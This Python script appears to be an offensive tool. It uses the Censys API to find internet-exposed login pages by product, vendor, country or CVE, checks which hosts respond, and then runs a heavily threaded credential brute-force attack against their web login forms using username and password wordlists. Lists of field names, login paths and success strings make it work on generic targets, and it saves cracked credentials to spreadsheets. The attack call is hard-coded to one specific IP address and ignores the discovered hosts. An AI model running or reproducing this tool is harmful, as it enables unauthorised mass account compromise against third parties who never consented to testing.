import censys.search
import requests
import pandas as pd
import threading
import urllib3
import time
import random

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
# Initialize Censys Search API client
def initialize_client():
    """
    Initialize the Censys Search API client.

    Returns:
        CensysHosts: The initialized client or None if initialization failed.
    """
    try:
        client = censys.search.CensysHosts()
        return client
    except Exception as e:
        print(f"Failed to initialize client: {e}")
        return None

# Query Censys with parameters
def query(client, hostname, pages, label, vendor=None, num=100, ser_name=None, region=None, vulnerability=None):
    # Construct the search query based on available parameters
    """
    Query Censys with parameters.

    Parameters:
        client (CensysHosts): The Censys Search API client.
        hostname (str): The hostname to search for.
        pages (int): The number of pages of results to retrieve.
        label (str): The label to search for.
        vendor (str, optional): The vendor to search for.
        num (int, optional): The number of results per page. Defaults to 100.
        ser_name (str, optional): The service name to search for.
        region (str, optional): The region to search for.
        vulnerability (str, optional): The vulnerability to search for.

    Returns:
        list: A list of results, which are dictionaries containing IP information.
    """
    
    search = []
    
    if ser_name:
        search.append(f'services.service_name:{ser_name}')
    
    if region:
        search.append(f'location.country_code:{region}')
    
    if hostname:
        search.append(f'services.software.product:{hostname}')

    if vendor:
        search.append(f'services.software.vendor:{vendor}')
    
    if vulnerability:
        search.append(f'vulnerabilities.cve:{vulnerability}')

    if label:
        search.append(f'labels:{label}')
    
    # Join all conditions with AND if multiple conditions are present
    search_query = ' AND '.join(search)
    print(search_query)

    try:
        all_results = []
        for page in range(1, pages + 1):  # Iterate over each page
            #get one page of results
            page_results = client.search(
                search_query,  
                per_page=num,  
                page=page      
            )
            all_results.extend(page_results)  # Add current page's results to the full list

        return all_results
    except Exception as e:
        print(f"Error during Censys query: {e}")
        return []

#saves alive and vulnerable ips to seperate excel files
def save_to_excel(alive, vulnerable):
    """
    Saves the alive and vulnerable IPs to separate Excel files.

    Parameters:
    alive (list): A list of alive IPs.
    vulnerable (list): A list of vulnerable IPs with credentials in the format of a list of dictionaries, each containing 'ip', 'username', and 'password' keys.

    Returns:
    None
    """
    alive_file = "alive_ips.xlsx"
    vulnerable_file = "vulnerable_ips.xlsx"
    
    try:
        # Save alive IPs to Excel
        if alive:
            df_alive = pd.DataFrame({'ip': alive})
            df_alive.to_excel(alive_file, index=False)
            print(f"Alive IPs saved to '{alive_file}'.")
        else:
            print("No alive IPs to save.")

        # Save vulnerable IPs with credentials to Excel
        if vulnerable:
            df_vulnerable = pd.DataFrame(vulnerable)
            df_vulnerable.to_excel(vulnerable_file, index=False)
            print(f"Vulnerable IPs saved to '{vulnerable_file}'.")
        else:
            print("No vulnerable IPs to save.")
    
    except PermissionError as e:
        print(f"Permission denied: {e}")
    except Exception as e:
        print(f"An error occurred while saving to Excel: {e}")

#checks which ips are alive
def check_alive_ips(ips):
    """
    Checks which IPs are alive by sending a GET request to each IP.

    Uses threads to speed up the process of checking multiple IPs.

    Returns a list of alive IPs.

    Parameters:
    ips (list): A list of IPs to check.

    Returns:
    list: A list of alive IPs.
    """
    alive_ips = []  # List to store alive IPs
    lock = threading.Lock()  # Lock to manage access to alive_ips list

    def check_ip(ip):
        """
        Checks if an IP is alive by sending a GET request to it.

        If the request is successful, the IP is considered alive and is added to the alive_ips list.

        Parameters:
        ip (str): The IP to check.

        Returns:
        None
        """
        try:
            response = requests.get(f'http://{ip}', timeout=2)
            if response.status_code == 200:
                print(f"Alive IP: {ip}")
                with lock:  # Lock the section where we append to the list
                    alive_ips.append(ip)  # Append to the alive_ips list
        except requests.RequestException:
            print(f"Dead IP: {ip}")

    threads = []
    for ip in ips:
        thread = threading.Thread(target=check_ip, args=(ip,))
        thread.start()
        threads.append(thread)  # Keep track of threads

    # Wait for all threads to complete
    for thread in threads:
        thread.join()
    
    return alive_ips  

def brute_force_login(ip_list, username_file, password_file, username_fields, password_fields, success_messages, error_messages, action_paths, num_threads=1000, delay=0.5):
    """
    Attempts to brute-force login using usernames and passwords from provided files, targeting multiple IPs and checking against multiple success and error messages.
    
    Args:
    - ip_list (list): List of IP addresses to target.
    - username_file (str): Filename containing usernames to attempt.
    - password_file (str): Filename containing passwords to attempt.
    - username_fields (list): List of potential username field names.
    - password_fields (list): List of potential password field names.
    - success_messages (list): List of success messages indicating a successful login.
    - error_messages (list): List of error messages indicating a failed login.
    - action_paths (list): List of potential action paths for the POST request.
    - num_threads (int): Number of threads to use for the brute-force attack.
    - delay (float): Delay in seconds between each request to avoid overloading the server.

    Returns:
    - list of dicts: Each dict contains 'ip', 'username', and 'password' for successful logins.
    """
    
    # Load usernames and passwords from files
    try:
        with open(username_file, 'r') as ufile:
            username_list = [line.strip() for line in ufile.readlines()]
        with open(password_file, 'r') as pfile:
            password_list = [line.strip() for line in pfile.readlines()]
    except FileNotFoundError as e:
        print(f"Error: {e}")
        return []

    # Create a list for user-pass-IP combinations
    credentials_list = [(ip, username, password) for ip in ip_list for username in username_list for password in password_list]

    # Create a lock for safe access to the credentials list and successful logins
    credentials_lock = threading.Lock()
    success_lock = threading.Lock()

    # List to hold successful login attempts
    successful_logins = []

    # Function to find form fields by checking the HTML content
    def find_form_fields(html, username_fields, password_fields):
        found_username_field = next((u_field for u_field in username_fields if u_field in html), None)
        found_password_field = next((p_field for p_field in password_fields if p_field in html), None)
        return found_username_field, found_password_field

    # Function to attempt a login on a specific IP
    def attempt_login():
        while True:
            with credentials_lock:
                if not credentials_list:
                    break  # Exit the loop if the list is empty
                ip, username, password = credentials_list.pop()  # Get a credential tuple safely

            # Send a GET request to the login page to retrieve the HTML form
            for action_path in action_paths:
                url = f"https://{ip}/{action_path}/"
                try:
                    response = requests.get(url, timeout=10)

                    if response.status_code != 200:
                        print(f"Failed to fetch login page from {ip}, status code: {response.status_code}")
                        break  # Break out of the loop for this IP if an error occurs

                    # Find username/password fields
                    found_username_field, found_password_field = find_form_fields(response.text, username_fields, password_fields)

                    # If fields are found, attempt to log in
                    if found_username_field and found_password_field:
                        payload = {
                            found_username_field: username,
                            found_password_field: password
                        }
                        login_response = requests.post(url, data=payload, timeout=10)

                        # Check for success
                        if any(success_msg in str(login_response.text) for success_msg in success_messages):
                            # Store successful login
                            with success_lock:
                                successful_logins.append({
                                    'ip': ip,
                                    'username': username,
                                    'password': password
                                })
                            print(f"Success! IP: {ip} | Username: {username} | Password: {password}")
                            return

                except requests.RequestException as e:
                    print(f"Error connecting to {ip}: {e}")
                    break  # Break out of the loop for this IP if an error occurs

            time.sleep(delay)  # Adjust the delay between requests to avoid overloading the server

    # Create a pool of threads to run the brute-force attack
    threads = []
    for _ in range(min(num_threads, len(credentials_list))):
        thread = threading.Thread(target=attempt_login)
        thread.start()
        threads.append(thread)

    # Wait for all threads to complete
    for thread in threads:
        thread.join()

    print("Brute-force attack finished.")
    return successful_logins  # Return the list of successful logins
# ask the required details from the user
def take_input():
    # Ask the user for the name of the service
    host_name = input("Enter software product: ")
    if host_name == '':
        host_name = None
    
    vendor = input("Enter software vendor/company (can leave blank): ")
    if vendor == '':
        vendor = None

    service_name = input("Specific service (leave empty if need all): ")
    if service_name == '':
        service_name = None

    # Calculate the number of pages and per-page results needed to meet the user's requirement
    while True:
        try:
            pages = int(input("The number pages you want (per page 100): "))
            if pages > 0:
                break
            else:
                print("Please enter a positive integer.")
        except ValueError:
            print("Please enter a valid input.")

    # Ask the user for the region they want to search in 
    region = input("Enter country code (leave empty for all): ")
    if region == '':
        region = None

    label = input("Add a label, default set to 'login-page' (leave empty if want default or enter 'n' for no label): ")
    if label == '':
        label = 'login-page'
    elif label == 'n':
        label = None

    return host_name, vendor, service_name, pages, region, label

# Basically the main func
def censys_process():
    host_name, vendor, service_name, pages, region, label = take_input()

        # Ask the user for the username and password files, with default values
    usernames_file = input("Enter the filename for usernames (default: short-usernames.txt): ") or "short-usernames.txt"
    passwords_file = input("Enter the filename for passwords (default: short-passwords.txt): ") or "short-passwords.txt"

    client = initialize_client()

    if client:
        # Query for all HTTP servers
        results = query(client, host_name,  pages, label, vendor=vendor, ser_name=service_name, region=region)  # Adjust the number of results as needed

        username_fields = [
            'username', 'user', 'email', 'login', 'user_login', 'user_name', 'login_id',
            'user_id', 'uid', 'login_name', 'identifier', 'user_email', 'account', 
            'user_identifier', 'login_user', 'member', 'email_address', 'useraccount', 
            'uname', 'name', 'account_name', 'signin', 'user_name_login','txtUserName'
        ]

        password_fields = [
            'password', 'pass', 'pwd', 'user_password', 'passwd', 'login_password', 
            'user_pass', 'account_password', 'auth_pass', 'auth_password', 'secret',
            'user_secret', 'login_pass', 'userpwd', 'member_password', 'passw', 'pw',
            'user_pw','txtPassword'
        ]

        success_messages = [
            "You logged into a secure area!",
            "Welcome",               # Common welcome message after successful login
            "Dashboard",             # Redirected to a user dashboard
            "Login successful",      # Explicit success message
            "You have logged in",    # General success confirmation
            "Redirecting to account",# Success message with redirect
            "Logged in successfully",
            "Sign in successful",
            "My account",
            "Profile",
            "Logout",                # Presence of a logout link means successful login
            "Successfully authenticated", 
            "Authentication succeeded",
            "Account overview",      
            "Welcome back",
            "Login completed",
            "Sign-in success"
        ]

        error_messages = [
            "Invalid username",        # Invalid username error
            "Invalid password",        # Invalid password error
            "Incorrect login details", # Generic invalid login message
            "Login failed",            # Explicit login failure
            "Unauthorized",            # 401 Unauthorized error
            "Access denied",           # Denied access due to failed credentials
            "Invalid credentials",     # Invalid user/pass combination
            "Please try again",        # Retry prompt
            "Username or password is incorrect",
            "Invalid email or password",
            "Wrong username or password",
            "Your login attempt was not successful", 
            "Too many failed login attempts",   # May appear after several failures
            "Account locked",          # After multiple failed attempts
            "Authentication failed",
            "Login unsuccessful",
            "Please check your credentials",
            "Unable to log in",
            "Error: invalid login",
            "Credentials are invalid",
            "Username not found"
        ]


        action_paths = [
            "authenticate",
            "login",
            "user/login",
            "admin/login",
            "auth/login",
            "signin",
            "user/signin",
            "admin/signin",
            "session/login",
            "account/login",
            "login.php",
            "signin.php",
            "authenticate",
            "auth",
            "login/authenticate",
            "user/authenticate",
            "loginProcess",
            "user_login",
            "loginForm",
            "adminLogin",
            "validate",
            "verify",
            "checklogin"
        ]

        # If results are empty, notify the user
        if not results:
            print("No results found from the Censys query.")
        ips = []
        for page in results:
            for host in page:
                if 'ip' in host:
                    ips.append(host['ip'])

        ips = list(set(ips))

        alive_ips = check_alive_ips(ips)

        vulnerable = brute_force_login(["66.241.125.119"],usernames_file, passwords_file, username_fields, password_fields, success_messages, error_messages, action_paths=action_paths)

        print("Alive IPs: ", alive_ips)
        print("Vulnerable IPs: ", vulnerable)

        if input("Would you like to save the results to excel files? (y/n): ") == 'y':
            save_to_excel(alive_ips, vulnerable)
        input("Press enter to exit")

if __name__ == '__main__':
    censys_process()
